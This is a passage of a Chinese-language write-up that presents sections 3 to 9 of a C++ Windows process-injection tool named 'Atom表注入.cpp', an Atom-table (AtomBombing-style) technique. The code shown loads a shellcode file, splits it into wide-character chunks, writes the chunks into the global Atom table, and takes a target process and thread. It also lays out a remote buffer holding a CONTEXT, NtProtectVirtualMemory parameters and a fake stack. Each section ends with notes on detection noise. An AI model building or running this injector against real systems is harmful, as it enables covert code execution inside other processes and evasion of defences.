    std::wstring wp = toWide(path);
    if (wp.empty()) throw CardError(1, "E_ARG", std::string(what) + " path is empty or not UTF-8");
    HANDLE h = CreateFileW(wp.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        // 不存在按“缺少”返回，由调用方区分显式配置/载荷文件的不同退出码
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) return false;
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", std::string(what) + " read denied");
        throw CardError(2, "E_INTERNAL", std::string(what) + " open failed: " + std::to_string(e));
    }
    // 先按文件头长度预检，避免配置/载荷超限时整文件读入内存
    LARGE_INTEGER sz{};
    if (GetFileSizeEx(h, &sz) && sz.QuadPart > (long long)maxBytes) {
        CloseHandle(h);
        throw CardError(overCode, overShort, std::string(what) + " exceeds size limit");
    }
    out.clear();
    BYTE buf[4096];
    for (;;) {
        DWORD got = 0;
        if (!ReadFile(h, buf, sizeof(buf), &got, nullptr)) {
            DWORD e = GetLastError();
            CloseHandle(h);
            throw CardError(2, "E_INTERNAL", std::string(what) + " read failed: " + std::to_string(e));
        }
        if (got == 0) break;  // 读完退出
        // 读入过程中再次校验累计大小，防止文件在读取期间增长超过上限
        if (out.size() + got > maxBytes) {
            CloseHandle(h);
            throw CardError(overCode, overShort, std::string(what) + " exceeds size limit");
        }
        out.insert(out.end(), buf, buf + got);
    }
    CloseHandle(h);
    return true;
}
```

条件：见卡头前提；读取路径须 ≤260 字符（配置/载荷校验在配置阶段完成）；拒绝访问退出 4，文件不存在返回 `false`。
检测/噪声：仅 `CreateFileW`/`ReadFile` 读取调用方指定目录内的配置或自备载荷文件；不修改文件内容。

### 4. 顶层扁平 JSON 配置解析

本段实现本卡需要的最小 JSON 解析：只解析顶层扁平对象，支持字符串（含 `\uXXXX` 与代理对）、数字、布尔与 null；嵌套对象/数组跳过并标为 `other`，重复键、尾随内容、控制字符等按 D02 归入 `E_JSON`。字符串转义解码时使用 `appendUtf8` 按码点编码 UTF-8。

```cpp
// Atom表注入.cpp 第 4/15 段：顶层扁平 JSON 配置解析
// appendUtf8：把 Unicode 码点按 1–4 字节编码追加到 UTF-8 字符串，供 \uXXXX 转义解码使用。
void appendUtf8(std::string& out, uint32_t cp) {
    if (cp < 0x80) {
        out.push_back((char)cp);
    } else if (cp < 0x800) {
        out.push_back((char)(0xC0 | (cp >> 6)));
        out.push_back((char)(0x80 | (cp & 0x3F)));
    } else if (cp < 0x10000) {
        out.push_back((char)(0xE0 | (cp >> 12)));
        out.push_back((char)(0x80 | ((cp >> 6) & 0x3F)));
        out.push_back((char)(0x80 | (cp & 0x3F)));
    } else {
        out.push_back((char)(0xF0 | (cp >> 18)));
        out.push_back((char)(0x80 | ((cp >> 12) & 0x3F)));
        out.push_back((char)(0x80 | ((cp >> 6) & 0x3F)));
        out.push_back((char)(0x80 | (cp & 0x3F)));
    }
}
// parseHex4：从 i 起读取 4 位十六进制并前进 i；不足 4 位或含非十六进制字符返回 false。
bool parseHex4(const std::string& t, size_t& i, uint32_t& v) {
    if (i + 4 > t.size()) return false;
    v = 0;
    for (int k = 0; k < 4; ++k) {
        char c = t[i + (size_t)k];
        v <<= 4;
        if (c >= '0' && c <= '9') v |= (uint32_t)(c - '0');
        else if (c >= 'a' && c <= 'f') v |= (uint32_t)(c - 'a' + 10);
        else if (c >= 'A' && c <= 'F') v |= (uint32_t)(c - 'A' + 10);
        else return false;
    }
    i += 4;
    return true;
}
// parseJsonString：解析带转义的 JSON 字符串写入 out；失败设置 err 并返回 false。
// 拒绝未转义控制字符、孤立代理项与未知转义，转义结果按 UTF-8 追加。
bool parseJsonString(const std::string& t, size_t& i, std::string& out, std::string& err) {
    if (i >= t.size() || t[i] != '"') { err = "expected string"; return false; }
    ++i;
    out.clear();
    while (i < t.size()) {
        unsigned char c = (unsigned char)t[i++];
        if (c == '"') return true;                    // 字符串结束
        if (c < 0x20) { err = "raw control char in string"; return false; }
        if (c != '\\') { out.push_back((char)c); continue; }
        if (i >= t.size()) { err = "truncated escape"; return false; }
        char e = t[i++];
        switch (e) {
            case '"': out.push_back('"'); break;
            case '\\': out.push_back('\\'); break;
            case '/': out.push_back('/'); break;
            case 'b': out.push_back('\b'); break;
            case 'f': out.push_back('\f'); break;
            case 'n': out.push_back('\n'); break;
            case 'r': out.push_back('\r'); break;
            case 't': out.push_back('\t'); break;
            case 'u': {
                uint32_t cp = 0;
                if (!parseHex4(t, i, cp)) { err = "bad \\u escape"; return false; }
                // 高代理必须紧跟 \u 低代理并合并为补充平面码点，孤立代理按非法拒绝
                if (cp >= 0xD800 && cp <= 0xDBFF) {
                    if (i + 2 > t.size() || t[i] != '\\' || t[i + 1] != 'u') {
                        err = "lone high surrogate"; return false;
                    }
                    i += 2;
                    uint32_t lo = 0;
                    if (!parseHex4(t, i, lo) || lo < 0xDC00 || lo > 0xDFFF) { err = "bad low surrogate"; return false; }
                    cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                } else if (cp >= 0xDC00 && cp <= 0xDFFF) {
                    err = "lone low surrogate"; return false;
                }
                appendUtf8(out, cp);
                break;
            }
            default: err = "unknown escape"; return false;
        }
    }
    err = "unterminated string";
    return false;
}
// skipNested：跳过未知的嵌套对象或数组到匹配闭合符，字符串内的括号不参与计数。
bool skipNested(const std::string& t, size_t& i, std::string& err) {
    char close = t[i] == '{' ? '}' : ']';
    int depth = 0;
    bool inStr = false;
    for (; i < t.size(); ++i) {
        char c = t[i];
        if (inStr) {
            if (c == '\\') ++i;                     // 跳过被转义的字符，避免误判结束引号
            else if (c == '"') inStr = false;
            continue;
        }
        if (c == '"') { inStr = true; continue; }
        if (c == '{' || c == '[') ++depth;
        else if (c == '}' || c == ']') {
            --depth;
            if (depth == 0) {
                if (c != close) { err = "mismatched bracket"; return false; }
                ++i;
                return true;
            }
        }
    }
    err = "unterminated nested value";
    return false;
}
// FlatJson：顶层对象条目；kind 0=字符串、1=数字、2=布尔、3=null、4=嵌套（other）。
struct FlatJson {
    struct Entry { std::string key; std::string value; int kind; };
    std::vector<Entry> entries;
    // find：按精确键名线性查找，字段数量少无需哈希表。
    const Entry* find(const char* k) const {
        for (const auto& e : entries) if (e.key == k) return &e;
        return nullptr;
    }
};
// parseFlatJson：解析顶层对象；成功时 err 为空串，失败时 err 给出原因（调用方转 E_JSON）。
FlatJson parseFlatJson(const std::string& t, std::string& err) {
    FlatJson fj;
    size_t i = 0;
    auto skipWs = [&]() {  // JSON 允许的四种空白
        while (i < t.size() && (t[i] == ' ' || t[i] == '\t' || t[i] == '\n' || t[i] == '\r')) ++i;
    };
    skipWs();
    if (i >= t.size() || t[i] != '{') { err = "top-level value must be object"; return fj; }
    ++i;
    skipWs();
    // 空对象直接结束，但仍须检查尾随内容
    if (i < t.size() && t[i] == '}') {
        ++i; skipWs();
        if (i != t.size()) err = "trailing content";
        return fj;
    }
    for (;;) {
        skipWs();
        std::string key;
        if (!parseJsonString(t, i, key, err)) return fj;
        skipWs();
        if (i >= t.size() || t[i] != ':') { err = "expected ':'"; return fj; }
        ++i; skipWs();
        if (i >= t.size()) { err = "missing value"; return fj; }
        FlatJson::Entry e; e.key = key;
        char c = t[i];
        if (c == '"') {
            e.kind = 0;
            if (!parseJsonString(t, i, e.value, err)) return fj;
        } else if (c == '-' || (c >= '0' && c <= '9')) {
            e.kind = 1;
            size_t st = i;
            while (i < t.size() && (isdigit((unsigned char)t[i]) || t[i] == '-' || t[i] == '+' ||
                   t[i] == '.' || t[i] == 'e' || t[i] == 'E')) ++i;
            e.value = t.substr(st, i - st);
        } else if (t.compare(i, 4, "true") == 0) {
            e.kind = 2; e.value = "true"; i += 4;
        } else if (t.compare(i, 5, "false") == 0) {
            e.kind = 2; e.value = "false"; i += 5;
        } else if (t.compare(i, 4, "null") == 0) {
            e.kind = 3; e.value = "null"; i += 4;
        } else if (c == '{' || c == '[') {
            e.kind = 4;
            if (!skipNested(t, i, err)) return fj;
        } else {
            err = "unexpected value token";
            return fj;
        }
        // 重复键按 D02 归 E_JSON，避免同名字段合并歧义
        for (const auto& prev : fj.entries) {
            if (prev.key == e.key) { err = "duplicate key"; return fj; }
        }
        fj.entries.push_back(std::move(e));
        skipWs();
        if (i < t.size() && t[i] == ',') { ++i; continue; }
        if (i < t.size() && t[i] == '}') { ++i; break; }
        err = "expected ',' or '}'";
        return fj;
    }
    skipWs();
    if (i != t.size()) err = "trailing content";
    return fj;
}
```

条件：见卡头前提；只解析顶层对象，未知嵌套字段跳过并在合并阶段忽略；语法、重复键、尾随内容、BOM、非 UTF-8 或超 1 MiB 由调用方转 `E_JSON`（退出 3）。
检测/噪声：纯内存解析，无系统调用与可观测行为。

### 5. 数值解析与命令行参数

本段实现 `envGet`、`parseDecU32` 与 `parseArgs`。命令行参数全部显式识别，未知参数、缺值或非十进制 `uint32` 一律抛 `E_ARG`（退出 1）；`hasXxx` 标记命令行是否已给出字段，供第 6 段按四层优先级合并时判断是否继续读取环境变量与 JSON。

```cpp
// Atom表注入.cpp 第 5/15 段：数值解析与命令行参数
// envGet：读取 CSKF_* 环境变量；未设置或为空串时返回 false，不覆盖已有层。
bool envGet(const char* name, std::string& out) {
    const char* v = std::getenv(name);
    if (!v || !*v) return false;
    out = v;
    return true;
}
// parseDecU32：严格十进制无符号 32 位解析（仅 0–9 且不超 4294967295），拒绝符号、空白与小数。
bool parseDecU32(const std::string& s, DWORD& out) {
    if (s.empty()) return false;
    unsigned long long v = 0;
    for (char c : s) {
        if (c < '0' || c > '9') return false;
        v = v * 10 + (unsigned long long)(c - '0');
        if (v > 0xFFFFFFFFull) return false;
    }
    out = (DWORD)v;
    return true;
}
// parseArgs：解析命令行到 Options；仅登记显式给出的字段，其余留待 loadConfig 按四层顺序补齐。
// 失败分支：未知参数、缺值、数值格式错误均抛 CardError(1,"E_ARG")。
Options parseArgs(int argc, char** argv) {
    Options o;
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        // 四个无值开关：--help 不加载配置直接退出，其余在流程中路由
        if (a == "--help") { o.help = true; continue; }
        if (a == "--selftest") { o.selftest = true; continue; }
        if (a == "--enumerate") { o.enumerateAtoms = true; continue; }
        if (a == "--no-verify") { o.noVerify = true; continue; }
        // 取值辅助：缺少下一个 argv 时返回 false，由调用方统一抛 E_ARG
        auto needVal = [&](std::string& v) -> bool {
            if (i + 1 >= argc) return false;
            v = argv[++i];
            return true;
        };
        std::string v;
        if (a == "--config") {
            if (!needVal(v)) throw CardError(1, "E_ARG", "--config missing value");
            o.configPath = v; o.explicitConfig = true; continue;
        }
        if (a == "--log-file") {
            if (!needVal(v)) throw CardError(1, "E_ARG", "--log-file missing value");
            o.logFile = v; o.hasLogFile = true; continue;
        }
        if (a == "--log-level") {
            if (!needVal(v)) throw CardError(1, "E_ARG", "--log-level missing value");
            o.logLevel = v; o.hasLogLevel = true; continue;
        }
        if (a == "--shellcode-file") {
            if (!needVal(v)) throw CardError(1, "E_ARG", "--shellcode-file missing value");
            o.shellcodeFile = v; o.hasShellcode = true; continue;
        }
        if (a == "--atom-data") {
            if (!needVal(v)) throw CardError(1, "E_ARG", "--atom-data missing value");
            o.atomData = v; o.hasAtomData = true; continue;
        }
        // 三个数值参数共用解析：目标 PID、目标 TID、每块宽字符数
        if (a == "--target-pid" || a == "--target-tid" || a == "--chunk-chars") {
            if (!needVal(v)) throw CardError(1, "E_ARG", a + " missing value");
            DWORD num = 0;
            if (!parseDecU32(v, num)) throw CardError(1, "E_ARG", a + " must be decimal uint32");
            if (a == "--target-pid") { o.targetPid = num; o.hasPid = true; }
            else if (a == "--target-tid") { o.targetTid = num; o.hasTid = true; }
            else { o.chunkChars = num; o.hasChunk = true; }
            continue;
        }
        // 未识别参数不静默忽略，避免拼写错误悄悄回退到默认值
        throw CardError(1, "E_ARG", "unknown argument: " + a);
    }
    return o;
}
```

条件：见卡头前提；数值只接受十进制文本，`--target-pid` 与 `--chunk-chars` 的范围在配置校验阶段检查；任意参数错误退出 1（`E_ARG`）。
检测/噪声：仅进程内参数解析，无系统调用；`--help` 只向 `stdout` 打印用法，不打开日志文件。

### 6. 四层配置合并与校验

本段按 D02 第 3.2 节实现 `loadConfig`：先解析配置路径（`--config` > `CSKF_CONFIG` > 编译默认），读取并检查配置文件的 BOM、UTF-8、JSON 语法与重复键；随后逐字段按「命令行 > 环境变量 > JSON > 编译期默认宏」合并，已知字段类型不符归 `E_VERIFY`（3）、数值越界归 `E_ARG`（1）；最后校验路径与范围、设置日志级别并打开 `<LOG_FILE>`（追加写，失败 `E_PERM` 退出 4）。

```cpp
// Atom表注入.cpp 第 6/15 段：四层配置合并与校验
// loadConfig：合并命令行/环境变量/JSON/编译默认宏并校验；成功时设置 g_logLevel 与 g_logFile。
// 失败分支：显式配置不存在 E_ARG(1)、JSON 语法/编码/重复键 E_JSON(3)、字段类型 E_VERIFY(3)、
//           范围/枚举/E_ATOM_DATA 长度 E_ARG(1)、日志文件被拒 E_PERM(4)。
void loadConfig(Options& o) {
    // 1) 配置路径：命令行 --config 已设 explicitConfig；否则读 CSKF_CONFIG；再否则用编译默认
    if (!o.explicitConfig) {
        std::string ev;
        if (envGet("CSKF_CONFIG", ev)) { o.configPath = ev; o.explicitConfig = true; }
        else o.configPath = CSKF_CONFIG_DEFAULT;
    }
    std::vector<BYTE> raw;
    bool found = false;
    // 路径为空表示显式关闭文件层；否则按 1 MiB 上限读取，超限归 E_JSON(3)
    if (!o.configPath.empty())
        found = readFileBytes(o.configPath, kMaxConfigBytes, raw, 3, "E_JSON", "config");
    FlatJson fj;
    if (found) {
        std::string text(reinterpret_cast<const char*>(raw.data()), raw.size());
        // D02 拒绝 UTF-8 BOM，避免解析游标被 BOM 字节偏移
        if (text.size() >= 3 && (unsigned char)text[0] == 0xEF &&
            (unsigned char)text[1] == 0xBB && (unsigned char)text[2] == 0xBF)
            throw CardError(3, "E_JSON", "UTF-8 BOM not allowed");
        if (text.empty() || !utf8Valid(text))
            throw CardError(3, "E_JSON", "config empty or not UTF-8");
        std::string jerr;
        fj = parseFlatJson(text, jerr);
        if (!jerr.empty()) throw CardError(3, "E_JSON", "invalid JSON: " + jerr);
    } else if (o.explicitConfig) {
        // 只有显式指定（命令行或环境变量）的配置缺失才退出 1；默认路径不存在跳过文件层
        throw CardError(1, "E_ARG", "explicit config not found: " + o.configPath);
    }
    // 2) 字符串字段合并辅助：JSON 值必须是字符串，否则 E_VERIFY
    auto jsonStr = [&](const char* key, std::string& out) -> bool {
        const FlatJson::Entry* e = fj.find(key);
        if (!e) return false;
        if (e->kind != 0) throw CardError(3, "E_VERIFY", std::string(key) + " must be a string");
        out = e->value;
        return true;
    };
    // 数值字段合并辅助：JSON 值必须是纯数字（拒绝浮点/指数），超 uint32 归 E_ARG
    auto jsonNum = [&](const char* key, DWORD& out) -> bool {
        const FlatJson::Entry* e = fj.find(key);
        if (!e) return false;
        if (e->kind != 1) throw CardError(3, "E_VERIFY", std::string(key) + " must be a number");
        for (char c : e->value)
            if (c < '0' || c > '9') throw CardError(3, "E_VERIFY", std::string(key) + " must be unsigned integer");
        DWORD n = 0;
        if (!parseDecU32(e->value, n)) throw CardError(1, "E_ARG", std::string(key) + " out of range");
        out = n;
        return true;
    };
    // 环境变量数值解析：格式错误按 D02 归 E_VERIFY(3)，不静默忽略
    auto envNum = [&](const char* env, DWORD& out) -> bool {
        std::string v;
        if (!envGet(env, v)) return false;
        DWORD n = 0;
        if (!parseDecU32(v, n)) throw CardError(3, "E_VERIFY", std::string("env ") + env + " is not uint32");
        out = n;
        return true;
    };
    // 字符串类字段：命令行已有值则不再读环境变量与 JSON
    if (!o.hasLogLevel) {
        std::string v;
        if (envGet("CSKF_LOG_LEVEL", v)) { o.logLevel = v; o.hasLogLevel = true; }
        else if (jsonStr("log_level", o.logLevel)) o.hasLogLevel = true;
    }
    if (!o.hasLogFile) {
        std::string v;
        if (envGet("CSKF_LOG_FILE", v)) { o.logFile = v; o.hasLogFile = true; }
        else if (jsonStr("log_file", o.logFile)) o.hasLogFile = true;
    }
    if (!o.hasShellcode) {
        std::string v;
        if (envGet("CSKF_SHELLCODE_FILE", v)) { o.shellcodeFile = v; o.hasShellcode = true; }
        else if (jsonStr("shellcode_file", o.shellcodeFile)) o.hasShellcode = true;
    }
    if (!o.hasAtomData) {
        std::string v;
        if (envGet("CSKF_ATOM_DATA", v)) { o.atomData = v; o.hasAtomData = true; }
        else if (jsonStr("atom_data", o.atomData)) o.hasAtomData = true;
    }
    // 数值类字段：命令行标记已设则保持，否则环境变量优先，其次 JSON；都没有时保留编译宏默认值
    if (!o.hasPid && !envNum("CSKF_TARGET_PID", o.targetPid)) jsonNum("target_pid", o.targetPid);
    if (!o.hasTid && !envNum("CSKF_TARGET_TID", o.targetTid)) jsonNum("target_tid", o.targetTid);
    if (!o.hasChunk && !envNum("CSKF_CHUNK_CHARS", o.chunkChars)) jsonNum("chunk_chars", o.chunkChars);
    // 3) 范围与格式校验：D02 路径 ≤260 字符；PID 避开 0 与 4；块长不超过单原子 255 宽字符上限
    if (o.logFile.empty() || o.logFile.size() > 260)
        throw CardError(1, "E_ARG", "log_file path must be 1..260 chars");
    if (o.shellcodeFile.empty() || o.shellcodeFile.size() > 260)
        throw CardError(1, "E_ARG", "shellcode_file path must be 1..260 chars");
    if (o.targetPid == 0 || o.targetPid == 4)
        throw CardError(1, "E_ARG", "target_pid invalid (0 and 4 rejected)");
    if (o.chunkChars < 1 || o.chunkChars > 255)
        throw CardError(1, "E_ARG", "chunk_chars must be 1..255 wide chars");
    // 探针原子内容：1–255 宽字符且不得含内嵌 NUL；UTF-8 转宽字符失败视为 E_ARG
    std::wstring wdata = toWide(o.atomData);
    if (wdata.empty() || wdata.size() > kMaxAtomChars || o.atomData.find('\0') != std::string::npos)
        throw CardError(1, "E_ARG", "atom_data must be 1..255 wide chars without NUL");
    int lv = levelFromName(o.logLevel);
    if (lv < 0) throw CardError(1, "E_ARG", "log_level must be DEBUG/INFO/WARN/ERROR");
    g_logLevel = lv;
    // 4) 打开日志文件（UTF-8 无 BOM，追加写）；被拒按 D02 归 E_PERM(4)
    std::wstring wlog = toWide(o.logFile);
    FILE* fp = nullptr;
    if (wlog.empty() || _wfopen_s(&fp, wlog.c_str(), L"ab") != 0 || !fp)
        throw CardError(4, "E_PERM", "cannot open log file: " + o.logFile);
    g_logFile = fp;
    // 记录合并结果摘要，不输出配置原文、载荷字节或原子内容
    emitLog(kLogInfo, "config.loaded", 0,
            "config loaded: log_level=" + o.logLevel + " chunk_chars=" + std::to_string(o.chunkChars) +
            " atom_data_len=" + std::to_string(wdata.size()) + " selftest=" + (o.selftest ? "1" : "0"));
}
```

条件：见卡头前提；默认 `./cskf.json` 不存在时跳过文件层继续；显式 `--config`/`CSKF_CONFIG` 不存在退出 1，配置文件读取被拒退出 4；JSON 语法/BOM/非 UTF-8/重复键退出 3（`E_JSON`），字段类型不符退出 3（`E_VERIFY`），范围/枚举/路径错误退出 1（`E_ARG`），日志文件打开失败退出 4（`E_PERM`）。
检测/噪声：`CreateFileW`/`ReadFile` 读取配置、`_wfopen_s` 追加写日志，属调用方受控目录内文件访问；`config.loaded` 只记级别、块长、探针长度与模式标记。

### 7. 载荷读取、UTF-16 重排与分块计划

本段读取 `<SHELLCODE_FILE>` 并按 Atom 字符串约束重排：每 2 字节按小端组成一个 16 位宽字符单元（奇数长度尾部在内存高位补 `0x00`，不改变原始字节数），检查任一单元是否为 `0x0000`（若是则 `E_VERIFY` 退出 3），再按 `<CHUNK_CHARS>`（1–255）切块，每块记录远端字节偏移。块内单元转成 `std::wstring` 供 `GlobalAddAtomW` 使用。

```cpp
// Atom表注入.cpp 第 7/15 段：载荷读取、UTF-16 重排与分块计划
// Chunk：一个 Atom 表项承载的宽字符单元；units 每项是测试载荷的两个字节（小端），byteOffset 为远端字节偏移。
struct Chunk {
    std::vector<uint16_t> units;
    size_t byteOffset = 0;
};
// PayloadPlan：原始载荷字节、按 CHUNK_CHARS 切分后的块与总宽字符数。
struct PayloadPlan {
    std::vector<BYTE> raw;
    std::vector<Chunk> chunks;
    size_t totalWchars = 0;
};
// readAndPlan：读取 <SHELLCODE_FILE>，按 2 字节小端宽字符重排并分块，全部块均可写入 1 个 Atom 表项。
// 失败分支：文件不存在 E_NOT_FOUND(1)；空文件或超 16 MiB E_VERIFY(3)；任一 0x0000 宽字符 E_VERIFY(3)。
PayloadPlan readAndPlan(const Options& o) {
    PayloadPlan p;
    // overCode=3/E_VERIFY：载荷超 16 MiB 属校验失败，不是参数错误
    if (!readFileBytes(o.shellcodeFile, kMaxShellcodeBytes, p.raw, 3, "E_VERIFY", "shellcode"))
        throw CardError(1, "E_NOT_FOUND", "shellcode file not found: " + o.shellcodeFile);
    if (p.raw.empty()) throw CardError(3, "E_VERIFY", "shellcode file is empty");
    // 每 2 字节组成一个小端 16 位宽字符；奇数长度末尾高字节补 0，执行字节数仍为 raw.size()
    size_t units = (p.raw.size() + 1) / 2;
    p.totalWchars = units;
    std::vector<uint16_t> all(units, 0);
    for (size_t i = 0; i < units; ++i) {
        uint16_t lo = p.raw[2 * i];
        uint16_t hi = (2 * i + 1 < p.raw.size()) ? p.raw[2 * i + 1] : 0;
        all[i] = (uint16_t)(lo | (hi << 8));
        // Atom 字符串以 NUL 终止，0x0000 宽字符会截断内容；不静默改写，直接拒绝并指出单元偏移
        if (all[i] == 0)
            throw CardError(3, "E_VERIFY", "NUL wide char at unit offset " + std::to_string(i * 2) +
                            "; payload must be pre-encoded without 0x0000 wide chars");
    }
    // 按 chunkChars 切块，块边界落在宽字符边界；每块不超过 255 个宽字符（约 510 字节）
    size_t per = o.chunkChars;
    for (size_t off = 0; off < units; off += per) {
        Chunk c;
        c.byteOffset = off * 2;  // 直接用作 remoteBuf 的目标偏移
        size_t n = (units - off < per) ? (units - off) : per;
        c.units.assign(all.begin() + (ptrdiff_t)off, all.begin() + (ptrdiff_t)(off + n));
        p.chunks.push_back(std::move(c));
    }
    return p;
}
// unitsToWideString：把一块的 16 位单元转成 std::wstring，供 GlobalAddAtomW 以 NUL 结尾字符串写入。
std::wstring unitsToWideString(const std::vector<uint16_t>& units) {
    std::wstring w;
    w.reserve(units.size());
    for (uint16_t u : units) w.push_back((wchar_t)u);
    return w;
}
```

条件：见卡头前提；`<SHELLCODE_FILE>` 须为自备测试载荷且大小 1 B–16 MiB；宽字符形态不得含 `0x0000`（测试载荷需自行避免连续零字节落在同一 16 位单元）；`--selftest` 下也只读取文件不写 Atom 表。
检测/噪声：`CreateFileW`/`ReadFile` 读取自备载荷文件，无目标侧行为；文件不存在、空文件、超限或含 NUL 宽字符时在写入任何 Atom 之前退出。

### 8. Atom 表写入、校验与区间枚举

本段封装会话全局 Atom 表操作：`addAtomChecked` 调用 `GlobalAddAtomW` 并处理返回 0（表项耗尽/参数非法，`E_INTERNAL` 退出 2），`verifyAtomContent` 用 `GlobalFindAtomW` 核对原子存在并用 `GlobalGetAtomNameW` 回读内容比对，`enumerateStringAtoms` 通过未文档化 `GlobalGetAtomTable` 枚举 `0xC000–0xFFFF` 再用 `GlobalGetAtomNameW` 过滤字符串原子（未文档化导出缺失时记 `WARN` 跳过，只记录 ATOM 值与长度不复制内容），`deleteAtomSafe` 删除本程序添加的原子，`hexAtom` 仅用于日志格式化。

```cpp
// Atom表注入.cpp 第 8/15 段：Atom 表写入、校验与区间枚举
// 未文档化 kernel32 导出 GlobalGetAtomTable 的原型：签名随 Windows 版本可能变化，写卡时按目标版本核对。
using PFN_GlobalGetAtomTable = UINT (WINAPI*)(ATOM nAtom, DWORD nEntries, ATOM* pAtomArray, DWORD* pnEntries);
// hexAtom：把 ATOM 值格式化成 0xXXXX 文本，仅用于日志与摘要，不含内存地址。
std::string hexAtom(ATOM a) {
    char b[16];
    snprintf(b, sizeof(b), "0x%04X", (unsigned)a);
    return std::string(b);
}
// addAtomChecked：调用 GlobalAddAtomW 写入宽字符串原子并校验返回的 ATOM 值。
// 失败分支：宽字符数不在 1..255 或含内嵌 NUL 抛 E_ARG(1)/E_VERIFY(3)；GlobalAddAtomW 返回 0
//           视为表项耗尽或输入非法，记 atom.add.fail 并抛 E_INTERNAL(2)。
ATOM addAtomChecked(const std::wstring& s, const char* what) {
    if (s.empty() || s.size() > kMaxAtomChars)
        throw CardError(1, "E_ARG", std::string(what) + " atom length invalid");
    if (s.find(L'\0') != std::wstring::npos)
        throw CardError(3, "E_VERIFY", std::string(what) + " atom contains NUL");
    SetLastError(0);
    ATOM a = GlobalAddAtomW(s.c_str());
    if (a == 0) {
        DWORD e = GetLastError();
        emitLog(kLogError, "atom.add.fail", 2, std::string("GlobalAddAtomW failed for ") + what,
                ("E_INTERNAL: GetLastError=" + std::to_string(e)).c_str());
        throw CardError(2, "E_INTERNAL", std::string("GlobalAddAtomW failed for ") + what +
                        " (atom table exhausted or invalid input)");
    }
    return a;
}
// verifyAtomContent：先以 GlobalFindAtomW 校验该字符串已在 Atom 表中且编号一致，再用
// GlobalGetAtomNameW 回读内容与期望比对；失败返回 false，不抛异常（调用方决定退出码）。
bool verifyAtomContent(ATOM a, const std::wstring& expect) {
    if (GlobalFindAtomW(expect.c_str()) != a) return false;
    wchar_t buf[kMaxAtomChars + 1];
    ZeroMemory(buf, sizeof(buf));
    // 第三个参数为缓冲可容纳宽字符数（含终止符），返回实际写入的字符数（不含终止符）
    UINT got = GlobalGetAtomNameW(a, buf, (int)(kMaxAtomChars + 1));
    if (got == 0 || got != expect.size()) return false;
    return std::wstring(buf, got) == expect;
}
// AtomInfo：枚举结果只保存 ATOM 值与名称长度，不保存或打印其他程序的原子内容。
struct AtomInfo {
    ATOM atom;
    UINT chars;
};
// enumerateStringAtoms：用 GlobalGetAtomTable 枚举 0xC000–0xFFFF 区间，再过滤出字符串原子。
// 签名未文档化：nAtom 为起始编号、nEntries 为数组容量、pnEntries 输出条目数；返回 UINT。
// 失败分支：kernel32 未加载抛 E_INTERNAL(2)；导出缺失时记 WARN 返回空表，不抛异常。
std::vector<AtomInfo> enumerateStringAtoms() {
    std::vector<AtomInfo> out;
    HMODULE k32 = GetModuleHandleW(L"kernel32.dll");
    if (!k32) throw CardError(2, "E_INTERNAL", "kernel32.dll not loaded");
    auto fn = reinterpret_cast<PFN_GlobalGetAtomTable>(GetProcAddress(k32, "GlobalGetAtomTable"));
    if (!fn) {
        emitLog(kLogWarn, "atom.enumerate.unsupported", 0,
                "GlobalGetAtomTable export not found; enumeration skipped");
        return out;
    }
    // 一次性请求区间内全部条目；数组在栈外（vector）分配，最大 16384 项
    std::vector<ATOM> arr(kAtomRangeCount, 0);
    DWORD count = 0;
    UINT rc = fn(kAtomRangeStart, kAtomRangeCount, arr.data(), &count);
    if (rc == 0 || count == 0) return out;
    if (count > kAtomRangeCount) count = kAtomRangeCount;  // 防御异常返回值越界
    wchar_t buf[kMaxAtomChars + 1];
    for (DWORD i = 0; i < count; ++i) {
        ATOM a = arr[i];
        if (a < kAtomRangeStart) continue;  // 只保留全局区间内的编号
        ZeroMemory(buf, sizeof(buf));
        // 整数原子（资源 ID）不会返回名称，GlobalGetAtomNameW 返回 0，据此过滤
        UINT n = GlobalGetAtomNameW(a, buf, (int)(kMaxAtomChars + 1));
        if (n > 0) out.push_back({ a, n });
    }
    return out;
}
// deleteAtomSafe：删除本程序添加的原子；失败只记 WARN（引用计数变化或已被删除），不中断流程。
void deleteAtomSafe(ATOM a, const char* what) {
    ATOM r = GlobalDeleteAtom(a);
    if (r != 0)
        emitLog(kLogWarn, "atom.delete.warn", 0, std::string("GlobalDeleteAtom non-zero for ") + what);
}
```

条件：见卡头前提；目标操作对象是当前会话全局 Atom 表（`GlobalAddAtomW` 写入项在 `0xC000–0xFFFF`）；`GlobalGetAtomTable` 为未文档化导出，版本不支持或签名差异时 `--enumerate` 只输出 0 并记 `WARN`；`GlobalAddAtomW` 返回 0 时退出 2，原子长度/NUL 错误退出 1 或 3。
检测/噪声：会话级 Atom 表写入表现为本进程对内核 USER 对象（Atom 表）的 `NtUserAddAtom`/`GlobalAddAtomW` 操作，`--enumerate` 遍历区间会产生同区间 `GlobalGetAtomNameW` 查询；探测原子与载荷块原子在会话内其他进程可枚举到，内容以 `ATOM` 值 + 宽字符形式驻留，直到被 `GlobalDeleteAtom` 删除。

### 9. 目标进程、线程枚举与远端内存布局

本段计算远端缓冲布局并准备句柄：`computeLayout` 把「载荷区 + 2 字节尾 NUL 填充、16 字节对齐」之后的区域划分为 `CONTEXT`、`NtProtectVirtualMemory` 参数槽与伪造栈；`openTargetProcess` 只申请清单要求的 `PROCESS_VM_OPERATION|PROCESS_VM_WRITE`；`openVerifyHandle` 另开只读句柄仅用于回读与查保护；`listTargetThreads` 用 Toolhelp 快照取目标线程列表；`openTargetThread` 申请 `THREAD_SET_CONTEXT|SYNCHRONIZE`；`allocRemoteBuffer` 以 `PAGE_READWRITE` 分配远端页。

```cpp
// Atom表注入.cpp 第 9/15 段：目标进程、线程枚举与远端内存布局
// alignUp16：向上对齐到 16 字节，用于远程 CONTEXT 与伪造栈的布局计算。
size_t alignUp16(size_t v) { return (v + 15) & ~(size_t)15; }
// RemoteLayout：目标进程内一块 PAGE_READWRITE 分配的远端缓冲布局。
// payload 区存放经 Atom 拷贝的测试载荷；其后依次为 CONTEXT、NtProtectVirtualMemory 参数槽与返回栈。
struct RemoteLayout {
    PVOID base = nullptr;          // VirtualAllocEx 返回的页对齐基址（即 remoteBuf）
    size_t total = 0;              // 总分配字节数
